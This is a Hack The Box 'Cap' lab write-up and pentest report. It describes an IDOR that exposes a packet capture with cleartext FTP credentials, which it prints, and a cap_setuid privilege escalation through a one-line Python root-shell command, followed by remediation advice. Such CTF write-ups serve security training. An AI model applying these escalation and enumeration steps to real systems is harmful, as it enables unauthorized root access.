# HTB-Cap---writeup-and-PT-report

# HTB — Cap

![Difficulty](https://img.shields.io/badge/Difficulty-Easy-yellow)
![OS](https://img.shields.io/badge/OS-Linux-blue)
![Date](https://img.shields.io/badge/Date-2026--03--28-lightgrey)

---

## Machine Info

| Field      | Details        |
|------------|----------------|
| IP         | 10.129.20.208  |
| OS         | Linux          |
| Difficulty | Easy           |

---

## Summary

Two vulnerabilities chained to full root:

1. **IDOR** — `/data/0` exposes another user's PCAP file containing cleartext FTP credentials
2. **Linux Capability Abuse** — `cap_setuid` on `python3.8` allows instant privilege escalation to root

---

## Steps

### Initial Access

1. **Nmap scan** → ports `21/tcp` (FTP), `22/tcp` (SSH), `80/tcp` (HTTP) open
2. **IDOR** — navigate to `http://10.129.20.208/data/0` instead of `/data/1`
3. **Download PCAP** → open in Wireshark
4. **Extract FTP credentials** from cleartext stream:
   - User: `nathan`
   - Password: `Buck3tH4TF0RM3!`
5. **SSH login:** `ssh nathan@10.129.20.208`
6. **Retrieve user flag:** `cat ~/user.txt`

### Privilege Escalation

7. **Enumerate capabilities:**
   ```bash
   getcap -r / 2>/dev/null
   # /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip
   ```
8. **Exploit `cap_setuid`:**
   ```bash
   python3.8 -c "import os; os.setuid(0); os.system('/bin/bash')"
   ```
9. **Root shell obtained** → `id` confirms `uid=0(root)`
10. **Retrieve root flag:** `cat /root/root.txt`

---

## Vulnerability Details

### Finding #1 — IDOR (Broken Access Control)

| Field      | Details                                                                    |
|------------|----------------------------------------------------------------------------|
| Severity   | Critical                                                                   |
| CVSS       | 9.1                                                                        |
| OWASP      | A01:2021 — Broken Access Control                                           |
| Root Cause | No authorization check on `/data/{id}` — sequential IDs trivially enumerable |

### Finding #2 — cap_setuid Privilege Escalation

| Field      | Details                                              |
|------------|------------------------------------------------------|
| Severity   | Critical                                             |
| Binary     | `/usr/bin/python3.8`                                 |
| Capability | `cap_setuid,cap_net_bind_service+eip`                |
| CWE        | CWE-269: Improper Privilege Management               |
| Root Cause | `cap_setuid+eip` allows `os.setuid(0)` without sudo  |

---

## Files

- `PT_Report_Cap_Public.pdf` — Full penetration test report
- `screenshots/` — Evidence screenshots
- `notes/` — Notes from the assessment

---

## Recommendations

- Enforce server-side authorization on `/data/{id}` — validate resource ownership
- Use random UUIDs instead of sequential IDs
- Remove capability: `setcap -r /usr/bin/python3.8`
- Audit all capabilities regularly: `getcap -r / 2>/dev/null`
- Replace FTP with SFTP to prevent cleartext credential exposure

---

## References

- [CWE-639: IDOR](https://cwe.mitre.org/data/definitions/639.html)
- [CWE-269: Improper Privilege Management](https://cwe.mitre.org/data/definitions/269.html)
- [Linux capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [GTFOBins — Python Capabilities](https://gtfobins.github.io/gtfobins/python/#capabilities)

---

## Contributors

- [@dani5843](https://github.com/dani5843)
